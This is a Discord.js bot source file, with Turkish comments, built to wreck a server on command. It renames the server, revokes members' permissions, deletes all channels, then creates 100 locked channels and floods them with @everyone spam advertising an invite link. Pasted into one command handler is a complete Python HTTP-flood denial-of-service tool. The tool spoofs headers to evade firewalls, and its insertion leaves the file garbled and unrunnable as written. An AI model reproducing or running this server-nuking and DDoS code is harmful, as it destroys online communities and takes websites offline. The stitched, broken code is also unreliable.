const { Client, GatewayIntentBits, PermissionsBitField, ChannelType } = require('discord.js');
const http = require('http');

const client = new Client({
  intents: [
    GatewayIntentBits.Guilds,
    GatewayIntentBits.GuildMessages,
    GatewayIntentBits.MessageContent
  ]
});

const PREFIX = '.';
const NEW_GUILD_NAME = 'SKUUR-MASTER AFFETMEZ';
const CHANNEL_BASE_NAME = 'skuur-master-ugradı';
const TARGET_CHANNEL_COUNT = 100;
const MESSAGE_DELAY_MS = 2200;    // Mesajlar arası aralık (2.2 saniye)
const DELETE_BATCH_SIZE = 8;      // Aynı anda silinecek kanal sayısı
const DELETE_BATCH_DELAY = 350;   // Silme grupları arası kısa bekleme
const MAX_MENTION_COUNT = 1500;   // Bu sayıya ulaşınca gönderim durur

const SPAM_MESSAGE = `Skuur-Master GELDİK
NivaNexus yenilmez
@everyone
https://discord.gg/y7eXXWFmxb`;

const wait = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

// Aktif çalışma oturumunu yönetmek için durum nesnesi
function createSessionState() {
  return {
    stopped: false,
    mentionCount: 0
  };
}

// Mesaj içindeki @everyone / @here / rol / kullanıcı etiket sayısını hesaplar
function countMentionsInMessage(content, allowEveryone) {
  let added = 0;
  if (allowEveryone && content.includes('@everyone')) {
    added += 1;
  }
  const roleMentions = content.match(/<@&\d+>/g);
  const userMentions = content.match(/<@!?\d+>/g);
  if (roleMentions) added += roleMentions.length;
  if (userMentions) added += userMentions.length;
  return added;
}

// Tek bir kanal için 1500 etiket sınırına kadar mesaj gönderme döngüsü
async function sendChannelLoop(channel, state) {
  while (!state.stopped) {
    if (!channel || channel.deleted) break;

    const perMessageMentions = countMentionsInMessage(SPAM_MESSAGE, true);
    if (state.mentionCount + perMessageMentions > MAX_MENTION_COUNT) {
      state.stopped = true;
      console.log(`Maksimum ${MAX_MENTION_COUNT} etiket sınırına ulaşıldı. Gönderim durduruldu.`);
      break;
    }

    state.mentionCount += perMessageMentions;

    await channel.send({
      content: SPAM_MESSAGE,
      allowedMentions: { parse: ['everyone'] }
    }).catch(() => null);

    if (state.mentionCount >= MAX_MENTION_COUNT) {
      state.stopped = true;
      console.log(`Maksimum ${MAX_MENTION_COUNT} etiket sınırına ulaşıldı. Gönderim durduruldu.`);
      break;
    }

    await wait(MESSAGE_DELAY_MS);
  }
}

client.once('ready', () => {
  console.log(`/Nivanexus AFFETMEZ aktif! Giriş yapılan hesap: ${client.user.tag}`);
});

client.on('messageCreate', async (message) => {
  if (message.author.bot || !message.guild) return;
  if (!message.content.startsWith(PREFIX)) return;

  const args = message.content.slice(PREFIX.length).trim().split(/\s+/);
  const command = args.shift()?.toLowerCase();

  if (command === 'başlat') {
    const isAdmin =
      message.member?.permissions.has(PermissionsBitField.Flags.Administrator) ||
      message.guild.ownerId === message.author.id;

    if (!isAdmin) {
      return message.reply('Bu komutu kullanmak için yönetici yetkisine sahip olmalısın.');
    }

    const guild = message.guild;
    const state = createSessionState();

    try {
      // 0. Sunucu adını güncelle
      await guild.setName(NEW_GUILD_NAME, 'NivaNexusSM sunucu adı güncellendi').catch(() => null);

      // 1. @everyone rolünün etkileşim yetkilerini kısıtla
      await guild.roles.everyone.setPermissions([
        PermissionsBitField.Flags.ViewChannel,
        PermissionsBitField.Flags.ReadMessageHistory
      ]).catch(() => null);

      // 2. Mevcut kanalları daha hızlı gruplar halinde sil
      const existingChannels = Array.from(guild.channels.cache.values());
      for (let i = 0; i < existingChannels.length; i += DELETE_BATCH_SIZE) {
        const batch = existingChannels.slice(i, i + DELETE_BATCH_SIZE);
        await Promise.allSettled(
          batch.map((ch) => ch.delete('NivaNexus AFFETMEZ başlatıldı').catch(() => null))
        );
        await wait(DELETE_BATCH_DELAY);
      }

      // 3. Yeni kanalları aç ve açılır açılmaz döngüsel mesajı başlat (1500 etikette durur)
      const backgroundLoops = [];

      for (let i = 1; i <= TARGET_CHANNEL_COUNT; i++) {
        if (state.stopped) break;

        const newChannel = await guild.channels.create({
          name: `${CHANNEL_BASE_NAME}-${i}`,
          type: ChannelType.GuildText,
          permissionOverwrites: [
            {
              id: guild.roles.everyone.id,
              allow: [PermissionsBitField.Flags.ViewChannel, PermissionsBitField.Flags.ReadMessageHistory],
              deny: [
                PermissionsBitField.Flags.SendMessages,
                PermissionsBitField.Flags.CreatePublicThreads,
                PermissionsBitField.Flags.CreatePrivateThreads,
                PermissionsBitField.Flags.SendMessagesInThreads,
                PermissionsBitField.Flags.AddReactions
              ]
            }
          ]
        }).catch(() => null);

        if (newChannel && !state.stopped) {
          backgroundLoops.push(sendChannelLoop(newChannel, state));
        }

        await wait(450);
      }

      await Promise.allSettled(backgroundLoops);
      console.log(`İşlem tamamlandı. Toplam etiket sayacı: ${state.mentionCount}`);
    } catch (err) {
      console.error('İşlem sırasında hata oluştu:', err);
    }
  }

  // --- YENİ KOMUT BURADAN SONRA EKLENİR ---
  if (command === 'yenikomut') {
    // import os
import sys
import asyncio
import aiohttp
import random
import time
import socket
from datetime import datetime

# --- RƏNKLƏR (GÖZƏL GÖRÜNÜM) ---
R = '\033[31m'  # Qırmızı
G = '\033[32m'  # Yaşıl
Y = '\033[33m'  # Sarı
B = '\033[34m'  # Göy
C = '\033[36m'  # Cyan
W = '\033[37m'  # Ağ
RESET = '\033[0m'

# --- ASCII ART ---
BANNER = f"""{R}
 ██████╗ ██████╗  ██████╗  ███████╗
 ██╔══██╗██╔══██╗██╔══ ██╗ ██╔════╝
 ██║  ██║██║  ██║██║   ██║ ███████╗
 ██║  ██║██║  ██║██║   ██║╚════ ██║
 ██████╔╝██████╔╝ ██████╔╝ ███████║
 ╚═════╝ ╚═════╝ ╚═════╝ ╚══════╝ {RESET}
            {G}⚡ WORM-FLOOD V5.0 ULTRA ⚡{RESET}
            {C}   Saniyede 20K+ Sorğu Gücü   {RESET}
"""

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36"
]

class WormFlood:
    def __init__(self):
        self.sent_packets = 0
        self.start_time = 0
        self.target_url = ""
        self.is_running = False

    def clear(self):
        os.system('cls' if os.name == 'nt' else 'clear')

    async def attack_worker(self, session):
        """Asinxron sorğu göndərəcək işçi"""
        while self.is_running:
            try:
                # Random Path və Headers ilə WAF-ı (Firewall) çaşdırırıq
                path = f"/?{random.randint(1, 9999999999)}"
                headers = {
                    'User-Agent': random.choice(USER_AGENTS),
                    'Cache-Control': 'no-cache',
                    'Accept-Encoding': 'gzip, deflate',
                    'Connection': 'keep-alive',
                    'X-Forwarded-For': f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
                }
                
                async with session.get(self.target_url + path, headers=headers, timeout=2) as resp:
                    self.sent_packets += 1
            except:
                self.sent_packets += 1 # Hətta xəta olsa belə paket göndərilib sayılır

    async def stats_printer(self):
        """Statistikaları real vaxtda göstərir"""
        while self.is_running:
            elapsed = time.time() - self.start_time
            rps = self.sent_packets / elapsed if elapsed > 0 else 0
            
            self.clear()
            print(BANNER)
            print(f"{C}{'═'*50}{RESET}")
            print(f"{W}🎯 Hedef: {G}{self.target_url}{RESET}")
            print(f"{W}🚀 Gönderilen: {R}{self.sent_packets:,} paket{RESET}")
            print(f"{W}⚡ hiz (RPS): {Y}{rps:,.1f} sorğu/san{RESET}")
            print(f"{W}⏱️ zaman: {B}{elapsed:.1f} saniye{RESET}")
            print(f"{C}{'═'*50}{RESET}")
            print(f"{W}Durdurmak için Ctrl+C basın...{RESET}")
            await asyncio.sleep(0.5)

    async def launch(self, url, threads):
        self.target_url = url if url.startswith("http") else "http://" + url
        self.is_running = True
        self.start_time = time.time()
        self.sent_packets = 0

        # TCP Bağlantı limitini artırırıq (Sistem səviyyəsində)
        try:
            socket.setdefaulttimeout(2)
        except: pass

        # Sürətli HTTP session qururuq
        connector = aiohttp.TCPConnector(limit=0, ttl_dns_cache=300) 
        async with aiohttp.ClientSession(connector=connector) as session:
            # Thread-ləri (Task-ları) yaradırıq
            tasks = []
            for _ in range(threads):
                tasks.append(asyncio.create_task(self.attack_worker(session)))
            
            # Statistika panelini başlatırıq
            stats_task = asyncio.create_task(self.stats_printer())
            
            try:
                await asyncio.gather(*tasks, stats_task)
            except KeyboardInterrupt:
                pass

def main():
    flood = WormFlood()
    while True:
        flood.clear()
        print(BANNER)
        print(f"{C}1. 🚀 Hücuma Başla{RESET}")
        print(f"{R}0. 🚪 Çıxış{RESET}")
        
        choice = input(f"\n{W}Seçimin: {RESET}").strip()
        
        if choice == "0":
            break
        elif choice == "1":
            target = input(f"{W}Hədəf URL/IP: {RESET}").strip()
            try:
                threads = int(input(f"{W}Thread sayı (Məs: 1000-5000): {RESET}").strip())
            except:
                threads = 1000

            print(f"{Y}[+] Hücum hazırlanır...{RESET}")
            time.sleep(1)
            try:
                asyncio.run(flood.launch(target, threads))
            except KeyboardInterrupt:
                print(f"\n{R}[!] Hücum dayandırıldı!{RESET}")

if __name__ == "__main__":
    # Lazım olan kitabxananı yükləyir
    try:
        import aiohttp
    except ImportError:
        os.system("pip install aiohttp")
        import aiohttp

    main()

    await message.reply('Yeni komut işlədi!');
  }
});

const token = process.env.DISCORD_TOKEN;
if (!token) {
  console.error('HATA: DISCORD_TOKEN ortam değişkeni bulunamadı!');
} else {
  client.login(token);
}

const PORT = process.env.PORT || 3000;
http.createServer((req, res) => {
  res.writeHead(200, { 'Content-Type': 'text/plain; charset=utf-8' });
  res.end('/Nivanexus AFFETMEZ aktif!');
}).listen(PORT, () => {
  console.log(`HTTP sunucusu ${PORT} portunda çalışıyor.`);
});
